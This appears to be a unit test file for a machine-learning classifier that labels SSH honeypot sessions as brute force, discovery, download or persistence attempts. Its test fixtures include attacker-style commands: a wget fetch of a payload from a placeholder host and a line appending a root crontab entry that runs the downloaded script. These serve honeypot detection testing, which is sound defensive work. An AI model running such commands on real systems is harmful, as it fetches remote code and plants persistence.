"""Unit and integration tests for Member 2 ML pipeline."""
from __future__ import annotations

import math
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from data.generate_synthetic import CLASSES
from ml.features import FEATURE_COLUMNS, extract_session_features, group_events_to_sessions
from ml.predict import predict_batch, predict_session


class TestMLPipeline(unittest.TestCase):
    def test_feature_extraction_empty_session(self) -> None:
        feats = extract_session_features({"session_id": "empty_01", "events": []})
        self.assertEqual(set(feats.keys()), set(FEATURE_COLUMNS))
        for val in feats.values():
            self.assertFalse(math.isnan(val))

    def test_predict_session_schema_and_probabilities(self) -> None:
        sample = {
            "session_id": "test_bf_01",
            "events": [
                {"eventid": "cowrie.session.connect", "timestamp": "2026-12-03T10:00:00Z"},
                *[
                    {"eventid": "cowrie.login.failed", "timestamp": f"2026-12-03T10:00:{i:02d}Z"}
                    for i in range(1, 25)
                ],
                {"eventid": "cowrie.session.closed", "timestamp": "2026-12-03T10:00:26Z"},
            ],
        }
        res = predict_session(sample)
        self.assertEqual(res["session_id"], "test_bf_01")
        self.assertEqual(res["prediction"], "brute_force")
        self.assertGreater(res["confidence"], 0.7)
        self.assertAlmostEqual(sum(res["probabilities"].values()), 1.0, places=2)
        self.assertEqual(set(res["probabilities"].keys()), set(CLASSES))

    def test_predict_batch_behaviours(self) -> None:
        sessions = [
            {
                "session_id": "s_recon",
                "events": [
                    {"eventid": "cowrie.login.success", "timestamp": "2026-12-03T10:00:00Z"},
                    {"eventid": "cowrie.command.input", "timestamp": "2026-12-03T10:00:02Z", "input": "whoami"},
                    {"eventid": "cowrie.command.input", "timestamp": "2026-12-03T10:00:04Z", "input": "uname -a"},
                    {"eventid": "cowrie.command.input", "timestamp": "2026-12-03T10:00:06Z", "input": "id"},
                    {"eventid": "cowrie.command.input", "timestamp": "2026-12-03T10:00:08Z", "input": "lscpu"},
                ],
            },
            {
                "session_id": "s_dl",
                "events": [
                    {"eventid": "cowrie.login.success", "timestamp": "2026-12-03T10:00:00Z"},
                    {"eventid": "cowrie.command.input", "timestamp": "2026-12-03T10:00:02Z", "input": "whoami"},
                    {
                        "eventid": "cowrie.command.input",
                        "timestamp": "2026-12-03T10:00:05Z",
                        "input": "wget http://example.invalid/payload.sh -O /tmp/p.sh",
                    },
                ],
            },
            {
                "session_id": "s_persist",
                "events": [
                    {"eventid": "cowrie.login.success", "timestamp": "2026-12-03T10:00:00Z"},
                    {
                        "eventid": "cowrie.command.input",
                        "timestamp": "2026-12-03T10:00:03Z",
                        "input": "echo '* * * * * /tmp/p.sh' >> /var/spool/cron/crontabs/root",
                    },
                ],
            },
        ]
        preds = predict_batch(sessions)
        self.assertEqual([p["prediction"] for p in preds], ["post_auth_discovery", "download_attempt", "persistence_attempt"])

    def test_group_flat_anonymized_events_and_empty_batch(self) -> None:
        self.assertEqual(predict_batch([]), [])
        flat_events = [
            {"session": "anon_01", "eventid": "cowrie.login.success", "src_pseudonym": "ip_9f3a1c", "timestamp": "2026-12-03T10:00:00Z"},
            {"session": "anon_02", "eventid": "cowrie.login.failed", "src_pseudonym": "ip_1a2b3c", "username": "REDACTED"},
            {"session": "anon_01", "eventid": "cowrie.command.input", "input": "wget http://example.invalid/a.sh", "timestamp": "2026-12-03T10:00:02Z"},
        ]
        grouped = group_events_to_sessions(flat_events)
        self.assertEqual(len(grouped), 2)
        preds = {p["session_id"]: p["prediction"] for p in predict_batch(grouped)}
        self.assertEqual(preds["anon_01"], "download_attempt")
        self.assertIn(preds["anon_02"], CLASSES)


if __name__ == "__main__":
    unittest.main()
